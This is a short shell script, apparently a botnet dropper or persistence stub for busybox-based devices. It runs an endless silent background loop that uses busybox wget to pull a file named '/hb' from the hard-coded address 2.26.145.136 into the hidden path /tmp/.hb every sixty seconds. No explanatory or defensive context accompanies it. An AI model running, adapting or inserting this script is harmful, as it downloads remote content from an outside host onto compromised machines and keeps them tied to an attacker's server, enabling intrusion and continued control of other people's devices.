#!/bin/sh
(while :; do /bin/busybox wget -g 2.26.145.136 -l /tmp/.hb -r /hb >/dev/null 2>&1; sleep 60; done) &
